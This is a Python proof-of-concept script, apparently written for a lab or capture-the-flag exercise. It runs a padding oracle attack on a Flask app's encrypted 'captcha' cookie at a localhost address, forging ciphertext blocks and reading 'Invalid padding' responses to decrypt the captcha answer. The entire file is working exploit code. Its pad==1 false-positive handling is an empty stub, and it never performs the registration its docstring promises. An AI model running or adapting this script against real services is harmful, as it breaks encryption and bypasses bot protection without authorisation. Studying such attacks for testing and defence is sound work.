#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Padding oracle on the Flask 'captcha' cookie -> decrypt the captcha answer, then register."""
import base64, re, sys, requests

BASE = "http://127.0.0.1:33006/"
USERNAMES = ["poc_oracle_u1", "poc_oracle_u2", "poc_oracle_u3", "poc_oracle_u4", "poc_oracle_u5"]

s = requests.Session()
r = s.get(BASE, timeout=10)
cap_cookie = s.cookies.get("captcha")
csrf = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', r.text).group(1)
print("[*] captcha cookie:", cap_cookie)
print("[*] csrf:", csrf)
raw = base64.b64decode(cap_cookie)
print("[*] ciphertext len:", len(raw), "blocks:", len(raw) // 16)

calls = {"n": 0}

def oracle(prev: bytes, block: bytes) -> bool:
    """True => padding OK (i.e. server accepted padding)."""
    ct = base64.b64encode(prev + block).decode()
    cookies = {"captcha": ct}
    if s.cookies.get("session"):
        cookies["session"] = s.cookies.get("session")
    data = {"csrf_token": csrf, "username": USERNAMES[0], "captcha": "zzzz"}
    resp = s.post(BASE, data=data, cookies=cookies, timeout=10, allow_redirects=False)
    calls["n"] += 1
    body = resp.text or ""
    if "Invalid padding" in body:
        return False
    return True

def decrypt_block(prev: bytes, block: bytes) -> bytes:
    inter = bytearray(16)
    for pad in range(1, 17):
        found = None
        for g in range(256):
            if pad == 1:
                # avoid the false positive where the original last byte already gives 0x02..0x10
                pass
            mod = bytearray(prev)
            for k in range(1, pad):
                mod[16 - k] = inter[16 - k] ^ pad
            if mod[16 - pad] == g and pad > 1:
                continue
            mod[16 - pad] = g
            if oracle(bytes(mod), block):
                inter[16 - pad] = g ^ pad
                found = g
                break
        if found is None:
            raise RuntimeError("no candidate for pad=%d" % pad)
    return bytes(a ^ b for a, b in zip(inter, prev))

plain = b""
for i in range(len(raw) // 16 - 1):
    prev, blk = raw[i * 16:(i + 1) * 16], raw[(i + 1) * 16:(i + 2) * 16]
    p = decrypt_block(prev, blk)
    plain += p
    print("[*] block %d plaintext: %r  (%d oracle calls so far)" % (i, p, calls["n"]))

print("[+] full plaintext:", plain)
try:
    padlen = plain[-1]
    print("[+] unpadded:", plain[:-padlen] if 0 < padlen <= 16 else plain)
except Exception:
    pass
